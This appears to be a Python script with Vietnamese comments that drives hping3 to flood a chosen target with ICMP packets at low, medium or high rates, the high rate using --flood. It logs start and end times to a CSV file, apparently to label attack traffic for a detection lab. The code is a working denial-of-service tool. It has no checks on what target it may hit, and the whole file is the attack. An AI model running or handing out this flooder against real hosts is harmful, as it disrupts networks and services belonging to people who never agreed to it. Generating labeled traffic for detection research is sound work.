import subprocess
import time
import csv
import os
import shutil
import signal

# ms giua cac goi, cang nho cang manh. 'high' dung che do --flood cua hping3.
LEVELS = {'low': 100, 'medium': 20, 'high': 2}


def _raise_exit(signum, frame):
    # SIGTERM/SIGINT -> SystemExit de khoi finally chay: dung hping3 va
    # van ghi flood_end (truoc day bi kill thi mat moc flood_end).
    raise SystemExit(128 + signum)


def run_flood(target, level, duration, size=64, events_csv=None):
    if events_csv is None:
        events_csv = os.getenv('FLOOD_EVENTS_CSV', 'events.csv')

    if level not in LEVELS:
        raise ValueError(f"level khong hop le: {level}")

    # hping3 can quyen root va phai co san tren host chay flood.
    if shutil.which('hping3') is None:
        raise RuntimeError("Khong tim thay hping3 (cai: sudo apt install hping3)")

    interval_ms = LEVELS[level]

    # Lenh co ban: ICMP, kich thuoc goi = size byte.
    cmd = ['hping3', '--icmp', '-d', str(size)]

    if level == 'high':
        # --flood: gui nhanh nhat co the, KHONG kem -i.
        cmd.append('--flood')
    else:
        # -i uX: cho X micro-giay giua 2 goi.
        cmd += ['-i', f'u{interval_ms * 1000}']

    cmd.append(target)

    signal.signal(signal.SIGTERM, _raise_exit)
    signal.signal(signal.SIGINT, _raise_exit)

    # Bo stdout/stderr cua hping3 de khong lam day terminal.
    proc = subprocess.Popen(
        cmd,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )

    start_ts = time.time()
    log_event(events_csv, 'flood_start', target, level, start_ts)

    try:
        time.sleep(duration)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait()

        # Trong finally: ghi flood_end ca khi bi dung som (SIGTERM).
        end_ts = time.time()
        log_event(events_csv, 'flood_end', target, level, end_ts)


def log_event(path, event_type, target, level, ts):
    new_file = not os.path.exists(path)

    with open(path, 'a', newline='') as f:
        writer = csv.writer(f)

        if new_file:
            writer.writerow(['ts', 'event_type', 'target', 'level'])

        writer.writerow([ts, event_type, target, level])


if __name__ == '__main__':
    import sys

    if len(sys.argv) < 4:
        print("Dung: sudo python3 flood.py <target> <low|medium|high> <duration_giay> [size_byte]")
        print("File su kien: bien moi truong FLOOD_EVENTS_CSV (mac dinh ./events.csv)")
        sys.exit(1)

    size = int(sys.argv[4]) if len(sys.argv) > 4 else 64
    run_flood(sys.argv[1], sys.argv[2], float(sys.argv[3]), size=size)
